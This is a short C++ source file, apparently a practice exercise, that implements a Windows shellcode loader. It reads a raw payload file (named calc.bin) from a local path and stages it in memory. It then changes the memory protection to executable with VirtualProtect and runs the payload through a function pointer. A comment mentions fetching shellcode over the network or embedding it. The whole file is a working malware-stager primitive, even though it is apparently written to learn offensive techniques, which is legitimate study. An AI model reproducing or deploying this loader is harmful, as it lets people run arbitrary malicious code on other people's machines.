// LoaderWin.cpp : This file contains the 'main' function. Program execution begins and ends there.
//

#include <stdio.h>
#include <Windows.h>

int main()
{
    //Read Payload
    HANDLE hFile = NULL;
    const char* pszFilePath = "C:\\Users\\pawel\\source\\repos\\Duck\\x64\\Debug\\calc.bin";//raw.bin / calc.bin
    DWORD dwFileSize = 0;
    DWORD dwBytesRead = 0;
    DWORD       dwOldProt = 0;
    PVOID       pShellcodeAddress = NULL;
    PBYTE pShellcode = NULL;

    //there are many different ways for reading/obtaining shellcode into the process e.g.
    // via net, already embedded, stored in different sections...
    // 
    //opening handle to file
    hFile = CreateFileA(
        pszFilePath,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[!] CreateFileA Failed With Error: %lu\n", GetLastError());
        return FALSE;
    }

    //https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-getfilesize
    dwFileSize = GetFileSize(hFile, NULL);
    if (dwFileSize == INVALID_FILE_SIZE || dwFileSize == 0) {
        printf("[!] GetFileSize Failed Or File Is Empty: %lu\n", GetLastError());
        CloseHandle(hFile);
        return FALSE;
    }

    //Allocate memory which will be used to store the payload
    pShellcodeAddress = VirtualAlloc(NULL, dwFileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (pShellcodeAddress == NULL)
    {
        printf("[!] VirtualAlloc Failed With Error: %ld \n", GetLastError());
        return -1;
    }


    if (!ReadFile(hFile, pShellcodeAddress, dwFileSize, &dwBytesRead, NULL) || dwBytesRead != dwFileSize) {
        printf("[!] ReadFile Failed With Error: %lu\n", GetLastError());
        VirtualFree(pShellcodeAddress, 0, MEM_RELEASE);
        CloseHandle(hFile);
        return FALSE;
    }

    //Change mem permissions
    if (!VirtualProtect(pShellcodeAddress, dwFileSize, PAGE_EXECUTE_READ, &dwOldProt))
    {
        printf("[!] VirtualProtect Failed With Error: %ld \n", GetLastError());
        return -1;
    }

    //Run the payload
    (*(VOID(*)()) pShellcodeAddress)(); //function pointer



}
